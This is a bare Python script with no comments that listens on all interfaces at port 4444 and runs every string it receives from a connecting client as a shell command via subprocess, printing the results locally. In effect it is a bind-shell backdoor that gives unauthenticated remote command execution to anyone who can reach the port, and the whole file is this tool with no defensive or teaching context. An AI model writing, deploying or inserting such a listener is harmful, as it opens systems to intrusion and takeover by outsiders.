import socket
import subprocess

HOST = '0.0.0.0'
PORT = 4444

s = socket.socket()
s.bind((HOST, PORT))
s.listen(1)

print("Listening on port", PORT)
conn, addr = s.accept()
print("Connected by", addr)

while True:
    command = conn.recv(1024).decode()

    if not command:
        break

    if command.lower() == "exit":
        break

    try:
        output = subprocess.getoutput(command)
        print(f"[OUTPUT]\n{output}\n")
    except Exception as e:
        print("Error:", str(e))

conn.close()
s.close()
